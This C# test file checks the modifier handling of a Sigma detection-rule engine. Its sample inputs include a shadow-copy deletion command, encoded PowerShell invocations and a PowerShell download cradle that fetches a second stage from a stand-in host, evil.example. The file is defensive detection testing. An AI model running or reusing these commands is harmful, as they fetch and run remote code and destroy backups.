// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using System.Text;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Core.Models.Sigma;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;

namespace Tum.Trust.Security.Tests;

/// <summary>Sigma value modifiers re, cidr, all, base64, base64offset, windash; unknown modifiers are rejected.</summary>
public class SigmaModifierTests
{
    private static readonly string[] WindashModifier = ["windash"];
    private static SigmaRule Rule(string fieldWithModifiers, params string[] values) => new()
    {
        Id = "mod-test",
        Title = "Modifier test",
        Selections =
        {
            ["selection"] = new Dictionary<string, List<string>>(StringComparer.OrdinalIgnoreCase)
            {
                [fieldWithModifiers] = values.ToList()
            }
        },
        Condition = "selection"
    };

    private static SigmaRuleEngine Engine(SigmaRule rule)
    {
        var engine = new SigmaRuleEngine();
        engine.RegisterRule(rule);
        return engine;
    }

    private static bool Matches(SigmaRuleEngine engine, string payload = "", string clientIp = "")
        => engine.Evaluate(new TumLogEntry { LogId = Guid.NewGuid().ToString("N"), PayloadSanitized = payload, ClientIp = clientIp })
            .Any(m => m.RuleId == "mod-test");

    [Fact]
    public void All_Requires_Every_Value()
    {
        var engine = Engine(Rule("CommandLine|contains|all", "vssadmin", "delete", "shadows"));

        Assert.True(Matches(engine, "vssadmin.exe delete shadows /all /quiet"));
        Assert.False(Matches(engine, "vssadmin.exe list shadows"));
    }

    [Fact]
    public void Re_Matches_A_Regular_Expression()
    {
        var engine = Engine(Rule("CommandLine|re", @"(?i)powershell(\.exe)?\s+-e(nc|ncodedcommand)?\s+[A-Za-z0-9+/=]{20,}"));

        Assert.True(Matches(engine, "PowerShell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"));
        Assert.False(Matches(engine, "powershell.exe -File script.ps1"));
    }

    [Fact]
    public void Re_With_Catastrophic_Backtracking_Times_Out_As_No_Match()
    {
        var engine = Engine(Rule("CommandLine|re", "^(a+)+$"));
        string evil = new string('a', 40) + "!";

        var sw = Stopwatch.StartNew();
        bool matched = Matches(engine, evil);
        sw.Stop();

        Assert.False(matched);
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(5), $"regex took {sw.Elapsed}");
    }

    [Fact]
    public void Invalid_Regex_Rejects_The_Rule()
    {
        var engine = Engine(Rule("CommandLine|re", "([unclosed"));
        Assert.Equal(0, engine.ActiveRuleCount);
    }

    [Fact]
    public void Cidr_Matches_IPv4_And_IPv6_Networks()
    {
        var v4 = Engine(Rule("ClientIp|cidr", "10.0.0.0/8", "192.168.1.0/24"));
        Assert.True(Matches(v4, clientIp: "10.20.30.40"));
        Assert.True(Matches(v4, clientIp: "192.168.1.77"));
        Assert.True(Matches(v4, clientIp: "::ffff:10.1.1.1"));   // IPv4-mapped IPv6
        Assert.False(Matches(v4, clientIp: "192.168.2.1"));
        Assert.False(Matches(v4, clientIp: "not-an-ip"));

        var v6 = Engine(Rule("ClientIp|cidr", "2001:db8::/32"));
        Assert.True(Matches(v6, clientIp: "2001:db8:1::5"));
        Assert.False(Matches(v6, clientIp: "2001:db9::1"));

        Assert.Equal(0, Engine(Rule("ClientIp|cidr", "10.0.0.0/33")).ActiveRuleCount);
    }

    [Fact]
    public void Base64_Matches_The_Encoded_Value()
    {
        var engine = Engine(Rule("CommandLine|base64|contains", "whoami /priv"));
        string encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes("whoami /priv"));

        Assert.True(Matches(engine, $"powershell -enc {encoded}"));
        Assert.False(Matches(engine, "whoami /priv"));   // plain text is not the encoded form
    }

    [Theory]
    [InlineData("")]
    [InlineData("x")]
    [InlineData("xy")]
    public void Base64Offset_Matches_The_Value_At_Any_Byte_Offset(string prefix)
    {
        var engine = Engine(Rule("CommandLine|base64offset|contains", "http://evil.example/stage2"));
        string blob = Convert.ToBase64String(Encoding.UTF8.GetBytes(prefix + "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/stage2')"));

        Assert.True(Matches(engine, blob));
    }

    [Fact]
    public void Windash_Matches_Every_Dash_Form()
    {
        var engine = Engine(Rule("CommandLine|windash|contains", " -enc "));

        foreach (string form in new[] { "-", "/", "–", "—", "―" })
        {
            Assert.True(Matches(engine, $"powershell.exe {form}enc ZQBjAGgAbwA="), form);
        }

        Assert.False(Matches(engine, "powershell.exe enc ZQBjAGgAbwA="));
    }

    [Fact]
    public void Windash_Varies_Each_Dash_Independently()
    {
        var engine = Engine(Rule("CommandLine|windash|contains", " -enc /nop "));

        Assert.True(Matches(engine, "powershell.exe -enc /nop x"));     // the rule's own text
        Assert.True(Matches(engine, "powershell.exe /enc -nop x"));     // swapped forms
        Assert.True(Matches(engine, "powershell.exe –enc /nop x"));
        Assert.False(Matches(engine, "powershell.exe -enc nop x"));
        Assert.True(SigmaModifiers.TryParse(WindashModifier, out var windash, out _));
        Assert.Equal(25, windash.ExpandValue(" -enc /nop ").Count());
    }

    [Fact]
    public void Values_With_No_Comparable_Form_Reject_Only_That_Rule()
    {
        var emptyOffset = Rule("CommandLine|base64offset|contains", "");          // no base64offset variants
        emptyOffset.Id = "empty-offset";
        var tooManyDashes = Rule("CommandLine|windash|contains", "-a -b -c -d -e"); // beyond the permutation cap
        tooManyDashes.Id = "too-many-dashes";
        var engine = new SigmaRuleEngine();
        engine.RegisterRules(new[] { emptyOffset, tooManyDashes, Rule("CommandLine|contains", "vssadmin") });

        Assert.Equal(1, engine.ActiveRuleCount);
        Assert.True(Matches(engine, "vssadmin delete shadows"));
    }

    [Fact]
    public void Unknown_Or_Conflicting_Modifiers_Reject_The_Rule_Instead_Of_Matching_Exactly()
    {
        // Before: an unrecognised modifier silently fell back to an exact match, so the rule loaded but never fired.
        Assert.Equal(0, Engine(Rule("CommandLine|gt", "5")).ActiveRuleCount);
        Assert.Equal(0, Engine(Rule("CommandLine|contains|endswith", "x")).ActiveRuleCount);
        Assert.Equal(0, Engine(Rule("StatusCode|contains", "40")).ActiveRuleCount);   // numeric field: exact only
    }

    [Fact]
    public void Existing_Modifiers_Still_Work()
    {
        Assert.True(Matches(Engine(Rule("CommandLine|startswith", "cmd.exe")), "cmd.exe /c whoami"));
        Assert.True(Matches(Engine(Rule("CommandLine|endswith", ".ps1")), "powershell -File run.ps1"));
        Assert.True(Matches(Engine(Rule("CommandLine", "whoami")), "WHOAMI"));
    }
}
